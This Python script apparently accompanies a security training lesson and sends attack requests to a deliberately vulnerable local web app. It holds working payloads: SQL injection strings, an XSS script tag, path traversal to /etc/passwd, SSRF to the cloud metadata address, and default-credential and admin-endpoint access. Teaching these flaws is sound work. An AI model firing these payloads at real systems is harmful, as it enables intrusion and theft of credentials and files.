"""
Test script to demonstrate vulnerabilities in the vulnerable application.
Run this script to test various security vulnerabilities.

WARNING: This script demonstrates security vulnerabilities.
Only run against your own test application!
"""

import requests
import json
from urllib.parse import quote

BASE_URL = "http://localhost:5000"

def print_header(title):
    print("\n" + "=" * 80)
    print(f"  {title}")
    print("=" * 80)

def print_vulnerability(name, description):
    print(f"\n[VULNERABILITY] {name}")
    print(f"Description: {description}")
    print("-" * 80)

def test_sql_injection():
    """Test SQL Injection vulnerabilities"""
    print_header("SQL INJECTION TESTS")
    
    print_vulnerability(
        "SQL Injection in User Lookup",
        "Direct string interpolation allows SQL injection"
    )
    
    # Test 1: Basic SQL injection
    print("\n1. Testing basic SQL injection...")
    response = requests.get(f"{BASE_URL}/api/user/1 OR 1=1")
    print(f"Response: {response.status_code}")
    print(f"Data: {response.text[:200]}...")
    
    # Test 2: Union-based injection
    print("\n2. Testing union-based injection...")
    response = requests.get(f"{BASE_URL}/api/user/1 UNION SELECT * FROM user")
    print(f"Response: {response.status_code}")
    
    # Test 3: Email-based injection
    print("\n3. Testing email-based SQL injection...")
    email = "admin@example.com' OR '1'='1"
    response = requests.get(f"{BASE_URL}/api/users/by-email?email={quote(email)}")
    print(f"Response: {response.status_code}")
    print(f"Data: {response.text}")

def test_no_validation():
    """Test lack of input validation"""
    print_header("INPUT VALIDATION TESTS")
    
    print_vulnerability(
        "No Input Validation",
        "Application accepts any input without validation"
    )
    
    # Test 1: Invalid email
    print("\n1. Testing invalid email...")
    data = {
        "username": "testuser",
        "email": "not-an-email",
        "password": "123"
    }
    response = requests.post(f"{BASE_URL}/api/users", json=data)
    print(f"Response: {response.status_code}")
    print(f"Data: {response.text}")
    
    # Test 2: XSS in username
    print("\n2. Testing XSS payload in username...")
    data = {
        "username": "<script>alert('XSS')</script>",
        "email": "xss@example.com",
        "password": "password123"
    }
    response = requests.post(f"{BASE_URL}/api/users", json=data)
    print(f"Response: {response.status_code}")

def test_weak_authentication():
    """Test weak authentication"""
    print_header("WEAK AUTHENTICATION TESTS")
    
    print_vulnerability(
        "Weak Authentication",
        "Plain text passwords, no rate limiting, information disclosure"
    )
    
    # Test 1: Login with default credentials
    print("\n1. Testing login with default admin credentials...")
    data = {
        "email": "admin@example.com",
        "password": "admin123"
    }
    response = requests.post(f"{BASE_URL}/api/login", json=data)
    print(f"Response: {response.status_code}")
    print(f"Data: {response.text}")
    
    # Test 2: Information disclosure
    print("\n2. Testing information disclosure...")
    data = {
        "email": "nonexistent@example.com",
        "password": "wrong"
    }
    response = requests.post(f"{BASE_URL}/api/login", json=data)
    print(f"Response: {response.status_code}")
    print(f"Data: {response.text}")
    print("Notice: Error reveals whether user exists!")

def test_broken_authorization():
    """Test broken authorization"""
    print_header("BROKEN AUTHORIZATION TESTS")
    
    print_vulnerability(
        "Broken Authorization",
        "Users can access admin endpoints and modify other users' data"
    )
    
    # First, login as regular user
    print("\n1. Creating a regular user...")
    user_data = {
        "username": "regularuser",
        "email": "regular@example.com",
        "password": "regular123"
    }
    requests.post(f"{BASE_URL}/api/users", json=user_data)
    
    print("\n2. Logging in as regular user...")
    login_data = {
        "email": "regular@example.com",
        "password": "regular123"
    }
    session = requests.Session()
    response = session.post(f"{BASE_URL}/api/login", json=login_data)
    print(f"Login response: {response.status_code}")
    
    # Test 1: Access admin endpoint
    print("\n3. Attempting to access admin endpoint as regular user...")
    response = session.get(f"{BASE_URL}/api/admin/users")
    print(f"Response: {response.status_code}")
    print(f"Data preview: {response.text[:200]}...")
    print("Notice: Regular user can access admin endpoint!")

def test_information_disclosure():
    """Test information disclosure"""
    print_header("INFORMATION DISCLOSURE TESTS")
    
    print_vulnerability(
        "Information Disclosure",
        "Error messages expose stack traces and internal details"
    )
    
    # Test 1: Debug endpoint exposes internal details
    print("\n1. Testing debug endpoint...")
    response = requests.get(f"{BASE_URL}/api/debug/user/999")
    print(f"Response: {response.status_code}")
    print(f"Data: {response.text}")
    print("Notice: Database connection string and internal details exposed!")
    
    # Test 2: Path traversal
    print("\n2. Testing path traversal...")
    data = {
        "filepath": "../../../etc/passwd"
    }
    response = requests.post(f"{BASE_URL}/api/files/read", json=data)
    print(f"Response: {response.status_code}")
    print(f"Data preview: {response.text[:300]}...")

def test_insecure_data_handling():
    """Test insecure data handling"""
    print_header("INSECURE DATA HANDLING TESTS")
    
    print_vulnerability(
        "Insecure Data Handling",
        "Passwords and sensitive data exposed in API responses"
    )
    
    # Test: Get user profile exposes password
    print("\n1. Getting user profile...")
    response = requests.get(f"{BASE_URL}/api/users/1/profile")
    print(f"Response: {response.status_code}")
    data = response.json()
    print(f"Data: {json.dumps(data, indent=2)}")
    print("Notice: Password is exposed in the response!")

def test_ssrf():
    """Test SSRF vulnerability"""
    print_header("SSRF TESTS")
    
    print_vulnerability(
        "Server-Side Request Forgery",
        "No URL validation allows internal network scanning"
    )
    
    # Test 1: Request localhost
    print("\n1. Testing SSRF to localhost...")
    data = {
        "url": "http://localhost:5000/"
    }
    response = requests.post(f"{BASE_URL}/api/fetch", json=data)
    print(f"Response: {response.status_code}")
    print("Notice: Can request internal resources!")
    
    # Test 2: Request metadata service (if running on cloud)
    print("\n2. Testing SSRF to metadata service...")
    data = {
        "url": "http://169.254.169.254/latest/meta-data/"
    }
    try:
        response = requests.post(f"{BASE_URL}/api/fetch", json=data, timeout=2)
        print(f"Response: {response.status_code}")
    except:
        print("Request timed out or failed (expected if not on cloud)")

def test_hardcoded_secrets():
    """Demonstrate hardcoded secrets"""
    print_header("HARDCODED SECRETS")
    
    print_vulnerability(
        "Hardcoded Secrets",
        "API keys and passwords visible in source code"
    )
    
    print("\n1. Checking source code for hardcoded secrets...")
    print("   Open vulnerable_app.py and look for:")
    print("   - API_KEY = 'sk_live_1234567890abcdef'")
    print("   - app.config['SECRET_KEY'] = 'dev-secret-key-12345'")
    print("   - DATABASE_PASSWORD = 'password123'")
    print("\n   These should be in environment variables or secret management!")

def main():
    """Run all vulnerability tests"""
    print("\n" + "=" * 80)
    print("  VULNERABILITY TESTING SCRIPT")
    print("  WARNING: Only run against your own test application!")
    print("=" * 80)
    
    try:
        # Check if server is running
        response = requests.get(BASE_URL, timeout=2)
        print(f"\n✓ Server is running at {BASE_URL}")
    except requests.exceptions.RequestException:
        print(f"\n✗ Cannot connect to {BASE_URL}")
        print("  Make sure the vulnerable application is running:")
        print("  python vulnerable_app.py")
        return
    
    # Run tests
    test_hardcoded_secrets()
    test_no_validation()
    test_sql_injection()
    test_weak_authentication()
    test_broken_authorization()
    test_information_disclosure()
    test_insecure_data_handling()
    test_ssrf()
    
    print("\n" + "=" * 80)
    print("  TESTING COMPLETE")
    print("=" * 80)
    print("\nRemember: These vulnerabilities should be fixed in production!")
    print("Watch the video walkthrough to learn how to fix each one.\n")

if __name__ == "__main__":
    main()
